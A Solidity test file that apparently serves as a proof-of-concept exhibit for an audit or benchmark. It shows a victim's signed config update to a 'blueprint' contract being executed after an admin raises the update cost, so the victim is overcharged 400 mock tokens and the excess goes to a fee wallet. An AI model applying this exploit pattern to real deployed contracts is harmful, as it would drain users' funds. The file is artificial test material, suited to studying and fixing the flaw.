// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9109_L05_r2 is ExhibitHarness {
    address internal victim = vm.addr(0xA11CE);
    address internal relayer = address(0xBEEF);
    address internal constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    bytes32 internal constant PROJECT = keccak256("proj-update-cost");
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";
    string internal constant UPDATED = "updated-config";
    string internal constant UPDATE_SERVER = "app.crestal.network";

    function exploit() internal override {
        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
        _impact("victim_loss", 400e18);

        _setupPayment();
        bytes32 requestID = _createDeployment();
        bytes memory sig = _signUpdate();

        _raiseUpdateCost();

        uint256 beforeBal = mockToken.balanceOf(victim);
        uint256 beforeFee = mockToken.balanceOf(FEE_WALLET);

        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJECT, requestID, UPDATED, sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        uint256 afterFee = mockToken.balanceOf(FEE_WALLET);

        assertEq(beforeBal - afterBal, 400e18, "victim charged execution-time update cost");
        assertEq(afterFee - beforeFee, 400e18, "excess fee transferred to fee wallet");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            PROJECT, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );
    }

    function _signUpdate() private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT, UPDATED, UPDATE_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _raiseUpdateCost() private {
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 400e18);
    }
}

